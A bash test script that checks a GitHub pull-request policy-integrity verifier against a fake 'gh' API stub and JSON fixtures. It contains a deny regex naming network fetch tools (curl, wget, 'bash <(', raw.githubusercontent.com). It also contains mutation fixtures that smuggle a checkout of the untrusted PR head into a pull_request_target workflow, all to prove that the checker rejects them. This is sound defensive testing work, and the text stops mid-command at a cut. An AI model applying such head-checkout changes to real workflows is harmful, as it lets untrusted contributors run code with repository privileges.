#!/usr/bin/env bash
# Offline RED/GREEN proofs for the base-trusted evaluator and merge-time run
# provenance verifier. The fake gh transport never touches GitHub.
set -euo pipefail

SCRIPT_DIR="$(CDPATH='' cd -- "$(dirname -- "$0")" && pwd)"
REPO_ROOT="$(CDPATH='' cd -- "$SCRIPT_DIR/../.." && pwd)"
VERIFY="$REPO_ROOT/scripts/verify_policy_integrity.sh"
WORKFLOW="$REPO_ROOT/.github/workflows/policy-integrity.yml"
WORKFLOW_BLOB="3ace4c0a0187feb784c9841cd91c8c0c5ca0f137"
SANDBOX="$(mktemp -d "${TMPDIR:-/tmp}/oort-policy-integrity-test.XXXXXX")"
STATE="$SANDBOX/state"
FAKE_GH="$SANDBOX/gh"
HEAD_SHA="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
BASE_SHA="bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
OTHER_SHA="cccccccccccccccccccccccccccccccccccccccc"
AUTHORITY_SHA="dddddddddddddddddddddddddddddddddddddddd"
NEW_AUTHORITY_SHA="eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee"
BASE_TIP_SHA="fedcba9876543210fedcba9876543210fedcba98"
MERGE_BASE_SHA="1111111111111111111111111111111111111111"
MERGE_BASE_TREE_SHA="2222222222222222222222222222222222222222"
BASE_TREE_SHA="abababababababababababababababababababab"
BASE_TIP_TREE_SHA="cdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcd"
HEAD_TREE_SHA="3333333333333333333333333333333333333333"
BLOB_SHA_A="4444444444444444444444444444444444444444"
BLOB_SHA_B="5555555555555555555555555555555555555555"
SUBMODULE_SHA_A="6666666666666666666666666666666666666666"
SUBMODULE_SHA_B="7777777777777777777777777777777777777777"
TREE_NODE_SHA_A="8888888888888888888888888888888888888888"
TREE_NODE_SHA_B="9999999999999999999999999999999999999999"
HEAD_REF="feat/42-policy"
POLICY_OWNER_ID=87296259
ATTACKER_ID=31337
WORKFLOW_ID=777
RUN_ID=9001
RUN_ATTEMPT=2
CHECK_SUITE_ID=8801
APP_ID=15368
STATUS_CREATOR_LOGIN="github-actions[bot]"
STATUS_CREATOR_ID=41898282
STATUS_CREATOR_TYPE="Bot"

cleanup() { rm -rf "$SANDBOX"; }
trap cleanup EXIT INT TERM
mkdir -p "$STATE"

fail() {
  echo "[policy-integrity-test] FAIL: $*" >&2
  exit 1
}

cat >"$FAKE_GH" <<'FAKE_GH'
#!/usr/bin/env bash
set -euo pipefail
STATE="${FAKE_POLICY_STATE:?}"
if [ "${1:-}" = "--version" ]; then
  echo "gh version fake"
  exit 0
fi
[ "${1:-}" = "api" ] || { echo "unexpected fake gh command: $*" >&2; exit 64; }
endpoint="${!#}"
printf '%s\n' "$endpoint" >>"$STATE/calls.log"
if [ -s "$STATE/fail_pattern" ] && printf '%s\n' "$endpoint" | grep -Fq "$(cat "$STATE/fail_pattern")"; then
  echo "simulated API failure: $endpoint" >&2
  exit 1
fi
case "$endpoint" in
  repos/example/oort)
    reads=0
    [ ! -f "$STATE/repo_reads" ] || reads="$(cat "$STATE/repo_reads")"
    reads=$((reads + 1))
    printf '%s\n' "$reads" >"$STATE/repo_reads"
    if [ "$reads" -ge 2 ] && [ -f "$STATE/repo.after.json" ]; then
      cat "$STATE/repo.after.json"
    else
      cat "$STATE/repo.json"
    fi
    ;;
  repos/example/oort/branches/main)
    reads=0
    [ ! -f "$STATE/authority_reads" ] || reads="$(cat "$STATE/authority_reads")"
    reads=$((reads + 1))
    printf '%s\n' "$reads" >"$STATE/authority_reads"
    if [ "$reads" -ge 2 ] && [ -f "$STATE/authority.after.json" ]; then
      cat "$STATE/authority.after.json"
    else
      cat "$STATE/authority.json"
    fi
    ;;
  repos/example/oort/branches/*)
    encoded_branch="${endpoint#repos/example/oort/branches/}"
    branch_key="$(printf '%s' "$encoded_branch" | sed 's/%2F/_/g; s/\//_/g')"
    reads=0
    [ ! -f "$STATE/branch_${branch_key}_reads" ] || reads="$(cat "$STATE/branch_${branch_key}_reads")"
    reads=$((reads + 1))
    printf '%s\n' "$reads" >"$STATE/branch_${branch_key}_reads"
    if [ "$reads" -ge 2 ] && [ -f "$STATE/branch-${branch_key}.after.json" ]; then
      cat "$STATE/branch-${branch_key}.after.json"
    elif [ -f "$STATE/branch-${branch_key}.json" ]; then
      cat "$STATE/branch-${branch_key}.json"
    else
      echo "unexpected fake branch endpoint: $endpoint" >&2
      exit 64
    fi
    ;;
  repos/example/oort/pulls/42)
    reads=0
    [ ! -f "$STATE/pr_reads" ] || reads="$(cat "$STATE/pr_reads")"
    reads=$((reads + 1))
    printf '%s\n' "$reads" >"$STATE/pr_reads"
    if [ "$reads" -ge 2 ] && [ -f "$STATE/pr.after.json" ]; then
      cat "$STATE/pr.after.json"
    else
      cat "$STATE/pr.json"
    fi
    ;;
  repos/example/oort/pulls/42/files\?per_page=100) cat "$STATE/files.json" ;;
  repos/example/oort/compare/*)
    range="${endpoint#repos/example/oort/compare/}"
    if [ -f "$STATE/compare-${range}.json" ]; then
      cat "$STATE/compare-${range}.json"
    else
      cat "$STATE/compare.json"
    fi
    ;;
  repos/example/oort/git/commits/*)
    sha="${endpoint#repos/example/oort/git/commits/}"
    if [ ! -f "$STATE/commit-${sha}.json" ]; then
      echo "unexpected fake git commit SHA: $sha" >&2
      exit 64
    fi
    cat "$STATE/commit-${sha}.json"
    ;;
  repos/example/oort/git/trees/*\?recursive=1)
    tree_sha="${endpoint#repos/example/oort/git/trees/}"
    tree_sha="${tree_sha%\?recursive=1}"
    if [ ! -f "$STATE/tree-${tree_sha}.json" ]; then
      echo "unexpected fake git tree SHA: $tree_sha" >&2
      exit 64
    fi
    cat "$STATE/tree-${tree_sha}.json"
    ;;
  repos/example/oort/issues/42/comments\?per_page=100)
    reads=0
    [ ! -f "$STATE/comments_reads" ] || reads="$(cat "$STATE/comments_reads")"
    reads=$((reads + 1))
    printf '%s\n' "$reads" >"$STATE/comments_reads"
    if [ "$reads" -ge 2 ] && [ -f "$STATE/comments.after.json" ]; then
      cat "$STATE/comments.after.json"
    else
      cat "$STATE/comments.json"
    fi
    ;;
  repos/example/oort/issues/42/events\?per_page=100)
    reads=0
    [ ! -f "$STATE/events_reads" ] || reads="$(cat "$STATE/events_reads")"
    reads=$((reads + 1))
    printf '%s\n' "$reads" >"$STATE/events_reads"
    if [ "$reads" -ge 2 ] && [ -f "$STATE/events.after.json" ]; then
      cat "$STATE/events.after.json"
    else
      cat "$STATE/events.json"
    fi
    ;;
  repos/example/oort/actions/workflows/policy-integrity.yml)
    reads=0
    [ ! -f "$STATE/workflow_reads" ] || reads="$(cat "$STATE/workflow_reads")"
    reads=$((reads + 1))
    printf '%s\n' "$reads" >"$STATE/workflow_reads"
    if [ "$reads" -ge 2 ] && [ -f "$STATE/workflow.after.json" ]; then
      cat "$STATE/workflow.after.json"
    else
      cat "$STATE/workflow.json"
    fi
    ;;
  repos/example/oort/commits/*/statuses\?per_page=100) cat "$STATE/statuses.json" ;;
  repos/example/oort/actions/runs/*/attempts/*/jobs\?per_page=100) cat "$STATE/jobs.json" ;;
  repos/example/oort/actions/runs/*/attempts/*) cat "$STATE/run.json" ;;
  repos/example/oort/check-suites/*) cat "$STATE/suite.json" ;;
  *) echo "unexpected fake gh API endpoint: $endpoint" >&2; exit 64 ;;
esac
FAKE_GH
chmod +x "$FAKE_GH"

write_base_branch_tip() {
  local branch="${1:-track/engine}"
  local tip_sha="${2:-$BASE_SHA}"
  local branch_key
  branch_key="$(printf '%s' "$branch" | tr '/' '_')"
  if [ "$branch" = "main" ]; then
    jq -n --arg name "$branch" --arg sha "$tip_sha" \
      '{name: $name, commit: {sha: $sha}}' >"$STATE/authority.json"
    rm -f "$STATE/authority.after.json"
  else
    jq -n --arg name "$branch" --arg sha "$tip_sha" \
      '{name: $name, commit: {sha: $sha}}' >"$STATE/branch-${branch_key}.json"
    rm -f "$STATE/branch-${branch_key}.after.json"
  fi
}

write_tip_compare() {
  local tip_sha="$1"
  local head_sha="$2"
  local status="$3"
  local ahead_by="$4"
  local behind_by="$5"
  local merge_base_sha="${6:-$tip_sha}"
  local total_commits="${7:-$ahead_by}"
  local commits_json='[]'
  if [ "$total_commits" -gt 0 ]; then
    commits_json="$(jq -n --arg head "$head_sha" '[{sha: $head}]')"
  fi
  jq -n \
    --arg tip "$tip_sha" \
    --arg head "$head_sha" \
    --arg status "$status" \
    --argjson ahead "$ahead_by" \
    --argjson behind "$behind_by" \
    --arg merge_base "$merge_base_sha" \
    --argjson total "$total_commits" \
    --argjson commits "$commits_json" '{
      url: ("https://api.github.com/repos/example/oort/compare/" + $tip + "..." + $head),
      status: $status,
      ahead_by: $ahead,
      behind_by: $behind,
      total_commits: $total,
      base_commit: {sha: $tip},
      merge_base_commit: {sha: $merge_base},
      commits: $commits
    }' >"$STATE/compare-${tip_sha}...${head_sha}.json"
}

write_small_commit_tree() {
  local commit_sha="$1"
  local tree_sha="$2"
  local policy_blob_sha="${3:-$BLOB_SHA_A}"
  local doc_blob_sha="${4:-$BLOB_SHA_A}"
  local extra_entries="${5:-[]}"

  jq -n --arg sha "$commit_sha" --arg tree "$tree_sha" \
    '{sha: $sha, tree: {sha: $tree}}' >"$STATE/commit-${commit_sha}.json"
  jq -n \
    --arg tree_sha "$tree_sha" \
    --arg sha_a "$BLOB_SHA_A" \
    --arg policy_sha "$policy_blob_sha" \
    --arg doc_sha "$doc_blob_sha" \
    --arg dir_a "$TREE_NODE_SHA_A" \
    --argjson extra "$extra_entries" '{
      sha: $tree_sha,
      truncated: false,
      tree: (
        [
          {path: "docs", mode: "040000", type: "tree", sha: $dir_a},
          {path: "AGENTS.md", mode: "100644", type: "blob", sha: $sha_a},
          {path: "scripts/local_gate.sh", mode: "100755", type: "blob", sha: $policy_sha},
          {path: "docs/bootstrap.md", mode: "100644", type: "blob", sha: $doc_sha}
        ] + $extra
      )
    }' >"$STATE/tree-${tree_sha}.json"
}

write_pr() {
  local author="${1:-kwakseongjae}"
  local changed="${2:-1}"
  local labels="${3:-[]}"
  local head="${4:-$HEAD_SHA}"
  local base="${5:-track/engine}"
  local base_sha="${6:-$BASE_SHA}"
  local author_id="${7:-}"
  local head_ref="${8:-$HEAD_REF}"
  if [ -z "$author_id" ]; then
    if [ "$author" = "kwakseongjae" ]; then
      author_id="$POLICY_OWNER_ID"
    else
      author_id="$ATTACKER_ID"
    fi
  fi
  jq -n \
    --argjson number 42 \
    --arg author "$author" --argjson author_id "$author_id" \
    --argjson changed "$changed" \
    --argjson labels "$labels" \
    --arg head "$head" \
    --arg base "$base" \
    --arg base_sha "$base_sha" --arg head_ref "$head_ref" '{
      number: $number, state: "open", user: {login: $author, id: $author_id},
      head: {ref: $head_ref, sha: $head}, base: {ref: $base, sha: $base_sha},
      changed_files: $changed, labels: $labels
    }' >"$STATE/pr.json"
  cp "$STATE/pr.json" "$STATE/pr.after.json"
  rm -f "$STATE/compare.json" "$STATE"/compare-*.json
  write_base_branch_tip "$base" "$base_sha"
  write_small_commit_tree "$base_sha" "$BASE_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
  write_small_commit_tree "$head" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B"
}

write_valid_audit() {
  local comment_sha="${1:-$HEAD_SHA}"
  local association="${2:-MEMBER}"
  local actor="${3:-kwakseongjae}"
  local comment_time="${4:-2026-08-12T01:00:00Z}"
  local label_actor="${5:-$actor}"
  local label_time="${6:-2026-08-12T01:00:01Z}"
  local actor_id label_actor_id
  if [ "$actor" = "kwakseongjae" ]; then actor_id="$POLICY_OWNER_ID"; else actor_id="$ATTACKER_ID"; fi
  if [ "$label_actor" = "kwakseongjae" ]; then label_actor_id="$POLICY_OWNER_ID"; else label_actor_id="$ATTACKER_ID"; fi
  jq -n \
    --arg sha "$comment_sha" --arg association "$association" \
    --arg actor "$actor" --argjson actor_id "$actor_id" --arg time "$comment_time" '[[{
      id: 101, user: {login: $actor, id: $actor_id}, author_association: $association,
      body: ("Policy-Integrity-Audit: " + $sha),
      created_at: $time, updated_at: $time
    }]]' >"$STATE/comments.json"
  jq -n \
    --arg actor "$label_actor" --argjson actor_id "$label_actor_id" --arg time "$label_time" '[[{
      id: 201, event: "labeled", actor: {login: $actor, id: $actor_id},
      label: {name: "policy-change-approved"}, created_at: $time
    }]]' >"$STATE/events.json"
  rm -f "$STATE/comments.after.json" "$STATE/events.after.json"
}

reset_runtime() {
  : >"$STATE/calls.log"
  rm -f "$STATE/pr_reads" "$STATE/comments_reads" "$STATE/events_reads" \
    "$STATE/workflow_reads" "$STATE/repo_reads" "$STATE/authority_reads" \
    "$STATE"/branch_*_reads \
    "$STATE/fail_pattern" \
    "$STATE/workflow.after.json"
}

run_evaluate() {
  reset_runtime
  FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
    "$VERIFY" --evaluate --repo example/oort --pr 42 \
      --expected-head "$HEAD_SHA" --expected-base track/engine \
      --expected-base-sha "$BASE_SHA"
}

expect_evaluate_red() {
  local name="$1"
  local expected="$2"
  reset_runtime
  if FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
    "$VERIFY" --evaluate --repo example/oort --pr 42 \
      --expected-head "$HEAD_SHA" --expected-base track/engine \
      --expected-base-sha "$BASE_SHA" >"$SANDBOX/out" 2>&1; then
    fail "$name passed instead of failing closed"
  fi
  grep -Fq "$expected" "$SANDBOX/out" \
    || fail "$name did not name '$expected': $(cat "$SANDBOX/out")"
}

expect_evaluate_api_red() {
  local name="$1"
  local pattern="$2"
  local expected="$3"
  reset_runtime
  printf '%s\n' "$pattern" >"$STATE/fail_pattern"
  if FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
    "$VERIFY" --evaluate --repo example/oort --pr 42 \
      --expected-head "$HEAD_SHA" --expected-base track/engine \
      --expected-base-sha "$BASE_SHA" >"$SANDBOX/out" 2>&1; then
    fail "$name API error passed instead of failing closed"
  fi
  grep -Fq "$expected" "$SANDBOX/out" \
    || fail "$name did not name '$expected': $(cat "$SANDBOX/out")"
  rm -f "$STATE/fail_pattern"
}

write_large_tree_fixture() {
  local mode="${1:-clean}"
  local changed_count="${2:-3000}"
  local author="${3:-kwakseongjae}"
  local labels="${4:-[]}"
  local extra_base_entries='[]'
  local extra_pr_base_entries=''
  local extra_head_entries='[]'
  local gen_count=2996

  case "$mode" in
    clean)
      # 2996 modified blobs + 1 added blob + 1 deleted blob + 1 changed symlink
      # + 1 changed submodule = 3000 leaf diffs (plus directory tree entries).
      ;;
    policy-modified)
      gen_count=2995
      extra_base_entries="$(jq -n --arg sha "$BLOB_SHA_A" '[{path: "scripts/local_gate.sh", mode: "100755", type: "blob", sha: $sha}]')"
      extra_head_entries="$(jq -n --arg sha "$BLOB_SHA_B" '[{path: "scripts/local_gate.sh", mode: "100755", type: "blob", sha: $sha}]')"
      ;;
    policy-deleted)
      # Include 2 non-policy renames so a bug that drops deleted paths still
      # reaches >= 3000 diffed paths and would silently PASS unless caught.
      gen_count=2995
      extra_base_entries="$(jq -n --arg sha "$BLOB_SHA_A" '[
        {path: "AGENTS.md", mode: "100644", type: "blob", sha: $sha},
        {path: "docs/ren-old-a.md", mode: "100644", type: "blob", sha: $sha},
        {path: "docs/ren-old-b.md", mode: "100644", type: "blob", sha: $sha}
      ]')"
      extra_head_entries="$(jq -n --arg sha "$BLOB_SHA_A" '[
        {path: "docs/ren-new-a.md", mode: "100644", type: "blob", sha: $sha},
        {path: "docs/ren-new-b.md", mode: "100644", type: "blob", sha: $sha}
      ]')"
      ;;
    policy-added)
      gen_count=2995
      extra_head_entries="$(jq -n --arg sha "$BLOB_SHA_B" '[{path: ".github/workflows/extra-gate.yml", mode: "100644", type: "blob", sha: $sha}]')"
      ;;
    policy-mode-changed)
      gen_count=2995
      extra_base_entries="$(jq -n --arg sha "$BLOB_SHA_A" '[{path: "scripts/verify_policy_integrity.sh", mode: "100644", type: "blob", sha: $sha}]')"
      extra_head_entries="$(jq -n --arg sha "$BLOB_SHA_A" '[{path: "scripts/verify_policy_integrity.sh", mode: "100755", type: "blob", sha: $sha}]')"
      ;;
    rename-superset)
      # Simulate 2 renames (each adds 2 paths to the tree diff vs 1 changed_file):
      # 2996 + 4 baseline + 2 extra = 3002 changed paths for changed_files=3000.
      extra_base_entries="$(jq -n --arg sha "$BLOB_SHA_A" '[
        {path: "docs/old-a.md", mode: "100644", type: "blob", sha: $sha},
        {path: "docs/old-b.md", mode: "100644", type: "blob", sha: $sha}
      ]')"
      extra_head_entries="$(jq -n --arg sha "$BLOB_SHA_A" '[
        {path: "docs/new-a.md", mode: "100644", type: "blob", sha: $sha},
        {path: "docs/new-b.md", mode: "100644", type: "blob", sha: $sha}
      ]')"
      ;;
    criss-cross-policy-revert)
      # Criss-cross merge shape: chosen merge-base and head share the old policy
      # blob while base_sha already has the approved newer blob. The 3,000 normal
      # diffs already satisfy changed_files on merge-base alone, so only the
      # base_sha tree diff catches the policy revert.
      extra_base_entries="$(jq -n --arg sha "$BLOB_SHA_A" '[{path: "scripts/local_gate.sh", mode: "100755", type: "blob", sha: $sha}]')"
      extra_pr_base_entries="$(jq -n --arg sha "$BLOB_SHA_B" '[{path: "scripts/local_gate.sh", mode: "100755", type: "blob", sha: $sha}]')"
      extra_head_entries="$(jq -n --arg sha "$BLOB_SHA_A" '[{path: "scripts/local_gate.sh", mode: "100755", type: "blob", sha: $sha}]')"
      ;;
    *)
      fail "unknown large tree fixture mode: $mode"
      ;;
  esac
  if [ -z "$extra_pr_base_entries" ]; then
    extra_pr_base_entries="$extra_base_entries"
  fi

  write_pr "$author" "$changed_count" "$labels"
  rm -f "$STATE/files.json"
  jq -n \
    --arg base "$BASE_SHA" \
    --arg merge_base "$MERGE_BASE_SHA" \
    --arg head "$HEAD_SHA" '{
      url: ("https://api.github.com/repos/example/oort/compare/" + $base + "..." + $head),
      permalink_url: ("https://github.com/example/oort/compare/example:" + $base[0:7] + "...example:" + $head[0:7]),
      status: "diverged",
      ahead_by: 1,
      behind_by: 2,
      total_commits: 1,
      base_commit: {sha: $base},
      merge_base_commit: {sha: $merge_base},
      commits: [{sha: $head}]
    }' >"$STATE/compare.json"
  jq -n --arg sha "$MERGE_BASE_SHA" --arg tree "$MERGE_BASE_TREE_SHA" \
    '{sha: $sha, tree: {sha: $tree}}' >"$STATE/commit-${MERGE_BASE_SHA}.json"
  jq -n --arg sha "$BASE_SHA" --arg tree "$BASE_TREE_SHA" \
    '{sha: $sha, tree: {sha: $tree}}' >"$STATE/commit-${BASE_SHA}.json"
  jq -n --arg sha "$HEAD_SHA" --arg tree "$HEAD_TREE_SHA" \
    '{sha: $sha, tree: {sha: $tree}}' >"$STATE/commit-${HEAD_SHA}.json"

  jq -n \
    --arg tree_sha "$MERGE_BASE_TREE_SHA" \
    --argjson count "$gen_count" \
    --arg sha_a "$BLOB_SHA_A" \
    --arg sub_a "$SUBMODULE_SHA_A" \
    --arg dir_a "$TREE_NODE_SHA_A" \
    --argjson extra "$extra_base_entries" '{
      sha: $tree_sha,
      truncated: false,
      tree: (
        [
          {path: "docs", mode: "040000", type: "tree", sha: $dir_a},
          {path: "docs/unchanged.md", mode: "100644", type: "blob", sha: $sha_a},
          {path: "docs/deleted-only.md", mode: "100644", type: "blob", sha: $sha_a},
          {path: "docs/link.md", mode: "120000", type: "blob", sha: $sha_a},
          {path: "vendor/submod", mode: "160000", type: "commit", sha: $sub_a}
        ] +
        [range(0; $count) | {
          path: ("docs/bulk-" + (.|tostring) + ".md"),
          mode: "100644",
          type: "blob",
          sha: $sha_a
        }] +
        $extra
      )
    }' >"$STATE/tree-${MERGE_BASE_TREE_SHA}.json"

  jq -n \
    --arg tree_sha "$BASE_TREE_SHA" \
    --argjson count "$gen_count" \
    --arg sha_a "$BLOB_SHA_A" \
    --arg sub_a "$SUBMODULE_SHA_A" \
    --arg dir_a "$TREE_NODE_SHA_A" \
    --argjson extra "$extra_pr_base_entries" '{
      sha: $tree_sha,
      truncated: false,
      tree: (
        [
          {path: "docs", mode: "040000", type: "tree", sha: $dir_a},
          {path: "docs/unchanged.md", mode: "100644", type: "blob", sha: $sha_a},
          {path: "docs/deleted-only.md", mode: "100644", type: "blob", sha: $sha_a},
          {path: "docs/link.md", mode: "120000", type: "blob", sha: $sha_a},
          {path: "vendor/submod", mode: "160000", type: "commit", sha: $sub_a}
        ] +
        [range(0; $count) | {
          path: ("docs/bulk-" + (.|tostring) + ".md"),
          mode: "100644",
          type: "blob",
          sha: $sha_a
        }] +
        $extra
      )
    }' >"$STATE/tree-${BASE_TREE_SHA}.json"

  jq -n \
    --arg tree_sha "$HEAD_TREE_SHA" \
    --argjson count "$gen_count" \
    --arg sha_a "$BLOB_SHA_A" \
    --arg sha_b "$BLOB_SHA_B" \
    --arg sub_b "$SUBMODULE_SHA_B" \
    --arg dir_b "$TREE_NODE_SHA_B" \
    --argjson extra "$extra_head_entries" '{
      sha: $tree_sha,
      truncated: false,
      tree: (
        [
          {path: "docs", mode: "040000", type: "tree", sha: $dir_b},
          {path: "docs/unchanged.md", mode: "100644", type: "blob", sha: $sha_a},
          {path: "docs/added-only.md", mode: "100644", type: "blob", sha: $sha_b},
          {path: "docs/link.md", mode: "120000", type: "blob", sha: $sha_b},
          {path: "vendor/submod", mode: "160000", type: "commit", sha: $sub_b}
        ] +
        [range(0; $count) | {
          path: ("docs/bulk-" + (.|tostring) + ".md"),
          mode: "100644",
          type: "blob",
          sha: $sha_b
        }] +
        $extra
      )
    }' >"$STATE/tree-${HEAD_TREE_SHA}.json"
}

write_valid_provenance() {
  write_pr kwakseongjae 1 '[]'
  printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
  printf '%s\n' '[[]]' >"$STATE/comments.json"
  printf '%s\n' '[[]]' >"$STATE/events.json"
  rm -f "$STATE/comments.after.json" "$STATE/events.after.json"
  printf '%s\n' '{"default_branch":"main"}' >"$STATE/repo.json"
  jq -n --arg sha "$AUTHORITY_SHA" '{name: "main", commit: {sha: $sha}}' \
    >"$STATE/authority.json"
  rm -f "$STATE/repo.after.json" "$STATE/authority.after.json"
  jq -n --argjson id "$WORKFLOW_ID" '{
    id: $id, name: "policy-integrity",
    path: ".github/workflows/policy-integrity.yml", state: "active"
  }' >"$STATE/workflow.json"
  jq -n \
    --argjson run "$RUN_ID" --argjson attempt "$RUN_ATTEMPT" \
    --arg creator_login "$STATUS_CREATOR_LOGIN" \
    --argjson creator_id "$STATUS_CREATOR_ID" \
    --arg creator_type "$STATUS_CREATOR_TYPE" '[[{
      id: 501, context: "Policy integrity gate", state: "success",
      target_url: ("https://github.com/example/oort/actions/runs/" + ($run|tostring) +
        "/attempts/" + ($attempt|tostring)),
      created_at: "2026-08-12T02:00:00Z",
      creator: {login: $creator_login, id: $creator_id, type: $creator_type}
    }]]' >"$STATE/statuses.json"
  jq -n \
    --argjson id "$RUN_ID" --argjson attempt "$RUN_ATTEMPT" \
    --argjson workflow "$WORKFLOW_ID" --arg base_sha "$BASE_SHA" \
    --argjson suite "$CHECK_SUITE_ID" --arg head "$HEAD_SHA" \
    --arg authority "$AUTHORITY_SHA" '{
      id: $id, run_attempt: $attempt, workflow_id: $workflow,
      path: ".github/workflows/policy-integrity.yml@main",
      event: "pull_request_target", head_branch: "feat/42-policy",
      head_sha: $head,
      display_title: ("policy-integrity authority=" + $authority + " pr=42 head=" + $head +
        " base=track/engine@" + $base_sha),
      status: "completed", conclusion: "success", check_suite_id: $suite
    }' >"$STATE/run.json"
  jq -n \
    --argjson id "$CHECK_SUITE_ID" --arg head "$HEAD_SHA" \
    --argjson app "$APP_ID" '{
      id: $id, head_sha: $head, app: {id: $app, slug: "github-actions"}
    }' >"$STATE/suite.json"
  jq -n \
    --argjson run "$RUN_ID" --arg head "$HEAD_SHA" '[{
      total_count: 1,
      jobs: [{
        id: 701, run_id: $run, name: "Trusted policy integrity evaluator",
        head_sha: $head, status: "completed", conclusion: "success"
      }]
    }]' >"$STATE/jobs.json"
}

write_valid_policy_provenance() {
  write_valid_provenance
  write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
  printf '%s\n' '[[{"filename":".github/workflows/pr-ci.yml","status":"modified"}]]' >"$STATE/files.json"
  write_valid_audit
}

run_verify() {
  reset_runtime
  FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
    "$VERIFY" --verify-run --repo example/oort --pr 42 \
      --expected-base track/engine --expected-base-sha "$BASE_SHA" \
      --output "$SANDBOX/provenance.json"
}

expect_verify_red() {
  local name="$1"
  local expected="$2"
  reset_runtime
  if FAKE_POLICY_STATE="$STATE" MOMO_GH_BIN="$FAKE_GH" \
    "$VERIFY" --verify-run --repo example/oort --pr 42 \
      --expected-base track/engine --expected-base-sha "$BASE_SHA" \
      >"$SANDBOX/out" 2>&1; then
    fail "$name provenance passed instead of failing closed"
  fi
  grep -Fq "$expected" "$SANDBOX/out" \
    || fail "$name did not name '$expected': $(cat "$SANDBOX/out")"
}

workflow_compliant() {
  local workflow="$1"
  local checkout_block step_count uses_count head_expression_count write_scope_count step_name
  [ "$(git hash-object --no-filters "$workflow")" = "$WORKFLOW_BLOB" ] || return 1
  grep -Fq '  pull_request_target:' "$workflow" || return 1
  grep -Fq '  statuses: write' "$workflow" || return 1
  write_scope_count="$(grep -Ec '^[[:space:]]+[[:alnum:]-]+: write$' "$workflow" || true)"
  [ "$write_scope_count" -eq 1 ] || return 1
  grep -Fq '      - edited' "$workflow" || return 1
  grep -Fq '    name: Trusted policy integrity evaluator' "$workflow" || return 1
  grep -Fq 'context="Policy integrity gate"' "$workflow" || return 1
  # shellcheck disable=SC2016 # Literal GitHub expression contract.
  grep -Fq 'authority=${{ github.workflow_sha }}' "$workflow" || return 1
  # shellcheck disable=SC2016 # Literal workflow shell contract.
  grep -Fq 'target_url="$run_url"' "$workflow" || return 1
  grep -Fq -- '--evaluate' "$workflow" || return 1
  step_count="$(awk '
    /^    steps:$/ { active=1; next }
    active && /^  [[:alnum:]_-]+:$/ { active=0 }
    active && /^      - / { count += 1 }
    END { print count + 0 }
  ' "$workflow")"
  [ "$step_count" -eq 5 ] || return 1
  for step_name in \
    'Checkout only the trusted base evaluator' \
    'Prove checkout is the event base, never the candidate' \
    'Evaluate API metadata with the trusted base policy' \
    'Publish the static context on the exact PR head' \
    'Fail the workflow when policy evaluation failed'; do
    [ "$(grep -Ec "^[[:space:]]+(- )?name: $step_name$" "$workflow" || true)" -eq 1 ] || return 1
  done
  uses_count="$(grep -Ec '^[[:space:]]*(- )?uses:' "$workflow" || true)"
  [ "$uses_count" -eq 1 ] || return 1
  grep -Eq '^[[:space:]]*uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1([[:space:]]|$)' \
    "$workflow" || return 1
  head_expression_count="$(grep -Fc 'github.event.pull_request.head.sha' "$workflow" || true)"
  [ "$head_expression_count" -eq 3 ] || return 1
  checkout_block="$(awk '
    /- name: Checkout only the trusted base evaluator/ { active=1 }
    active && /- name: Prove checkout/ { exit }
    active { print }
  ' "$workflow")"
  # shellcheck disable=SC2016 # Literal GitHub expression; it must not expand here.
  grep -Fq 'ref: ${{ github.event.pull_request.base.sha }}' <<<"$checkout_block" || return 1
  grep -Fq 'fetch-depth: 1' <<<"$checkout_block" || return 1
  grep -Fq 'persist-credentials: false' <<<"$checkout_block" || return 1
  grep -Fq 'sparse-checkout: scripts/verify_policy_integrity.sh' <<<"$checkout_block" || return 1
  grep -Fq 'sparse-checkout-cone-mode: false' <<<"$checkout_block" || return 1
  if grep -Fq 'github.event.pull_request.head' <<<"$checkout_block"; then return 1; fi
  if grep -Eq '(^|[[:space:]])(npm|npx|pnpm|yarn|cargo|make|docker|curl|wget)[[:space:]]|git (fetch|clone|checkout|switch|reset)|gh pr checkout|refs/pull/|github\.head_ref|raw\.githubusercontent\.com|codeload\.github\.com|/(contents|tarball|zipball|git/blobs|git/trees)/|(^|[[:space:]])(ba)?sh[[:space:]]+<\(' "$workflow"; then return 1; fi
  if grep -E '^[[:space:]]*(- )?uses:' "$workflow" \
    | grep -Ev '@[0-9a-f]{40}([[:space:]]|$)' >/dev/null; then
    return 1
  fi
}

# Static candidate-execution absence and mutation proof. This local fixture is
# the evidence for the one initial #1302 track/engine -> main landing chain,
# where the base cannot run a workflow it does not contain. Once main contains
# the workflow and all canonical refs are aligned, the documented gate has no
# further exception.
workflow_compliant "$WORKFLOW" || fail "trusted workflow can execute candidate state or lost its status contract"
cp "$WORKFLOW" "$SANDBOX/candidate-checkout.yml"
sed -i.bak 's/ref: \${{ github.event.pull_request.base.sha }}/ref: ${{ github.event.pull_request.head.sha }}/' \
  "$SANDBOX/candidate-checkout.yml"
if workflow_compliant "$SANDBOX/candidate-checkout.yml"; then
  fail "candidate checkout mutation was accepted"
fi

cp "$WORKFLOW" "$SANDBOX/candidate-second-checkout.yml"
cat >>"$SANDBOX/candidate-second-checkout.yml" <<'SECOND_CHECKOUT'
      - name: Candidate checkout smuggling
        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.head.sha }}
SECOND_CHECKOUT
if workflow_compliant "$SANDBOX/candidate-second-checkout.yml"; then
  fail "second candidate checkout mutation was accepted"
fi

cp "$WORKFLOW" "$SANDBOX/candidate-download.yml"
# shellcheck disable=SC2016 # Mutate with literal workflow env references.
sed -i.bak '/bash scripts\/verify_policy_integrity.sh \\/i\
